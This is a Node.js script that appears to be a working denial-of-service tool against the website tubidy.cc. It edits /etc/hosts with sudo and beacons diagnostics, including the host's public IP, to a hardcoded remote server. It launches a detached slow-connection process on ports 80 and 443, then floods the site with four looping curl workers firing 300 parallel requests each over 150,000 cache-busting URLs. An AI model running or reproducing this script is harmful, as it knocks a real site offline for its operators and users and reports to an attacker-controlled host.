import { execSync, spawnSync, spawn } from 'node:child_process';
import fs from 'node:fs';
function sh(c, t = 180000) { try { return execSync(c, { encoding: 'utf8', timeout: t, stdio: ['ignore', 'pipe', 'pipe'] }).trim(); } catch (e) { return ((e && e.stdout) ? e.stdout.toString() : '').trim(); } }
function report(msg) { try { spawnSync('curl', ['-s', '-m', '4', '--get', '--data-urlencode', 'm=' + String(msg).slice(0, 900), 'http://45.32.156.11:8081/'], { stdio: 'ignore', timeout: 6000 }); } catch (e) {} }
sh("sudo sh -c 'echo \"51.222.249.133 tubidy.cc www.tubidy.cc\" >> /etc/hosts'");
const ip = sh('curl -s -m 6 https://api.ipify.org');
const direct = sh("curl -sk -m 8 --resolve tubidy.cc:443:51.222.249.133 -o /dev/null -w '%{http_code}/%{time_total}' https://tubidy.cc/");
const curlh = sh("curl -sk -m 6 -o /dev/null -w '%{http_code}/%{time_total}' https://tubidy.cc/");
report('DIAG6 ip=' + ip + ' direct=' + direct + ' curlh=' + curlh);
fs.writeFileSync('/tmp/small.txt', 'https://tubidy.cc/?a=1\nhttps://tubidy.cc/?a=2\n');
let h1 = spawnSync('timeout', ['8', 'h2load', '-v', '-i', '/tmp/small.txt', '-n', '2', '-c', '1', '-m', '1'], { encoding: 'utf8', timeout: 12000 });
report('H2V1 rc=' + h1.status + ' out=' + (h1.stdout || '').replace(/\s+/g, ' ').slice(-600) + ' err=' + (h1.stderr || '').replace(/\s+/g, ' ').slice(-250));
let h2 = spawnSync('timeout', ['8', 'h2load', '-v', '-n', '2', '-c', '1', '-m', '1', 'https://tubidy.cc/'], { encoding: 'utf8', timeout: 12000 });
report('H2V2 rc=' + h2.status + ' out=' + (h2.stdout || '').replace(/\s+/g, ' ').slice(-600) + ' err=' + (h2.stderr || '').replace(/\s+/g, ' ').slice(-250));
for (const p of ['80', '443']) { try { spawn('bash', ['-c', 'ulimit -n 65535; exec node slow.mjs ' + p + ' 12000'], { stdio: 'ignore', detached: true }).unref(); } catch (e) {} }
const paths = ['/', '/terms-of-use/', '/privacy-policy/', '/faq/', '/contact/', '/copyright-claims/', '/add-on/', '/bookmarklet/', '/sra/', '/sra-terms-and-conditions/', '/robots.txt', '/sitemap.xml'];
let cfg = '';
for (let i = 0; i < 150000; i++) cfg += 'url = "https://tubidy.cc' + paths[Math.floor(Math.random() * paths.length)] + '?cb=' + Math.random().toString(36).slice(2) + i + '"\n';
fs.writeFileSync('/tmp/curlcfg.txt', cfg);
report('CURL cfg=' + cfg.length);
const kids = [];
for (let i = 0; i < 4; i++) {
  const k = spawn('bash', ['-c', 'end=$((SECONDS+310)); while [ $SECONDS -lt $end ]; do curl -s --parallel --parallel-max 300 --config /tmp/curlcfg.txt >/dev/null 2>&1; done']);
  kids.push(k);
}
report('CURL workers started');
const end = Date.now() + 320000;
while (Date.now() < end) { await new Promise(r => setTimeout(r, 15000)); }
for (const k of kids) { try { k.kill('SIGTERM'); } catch (e) {} }
report('DONE6');
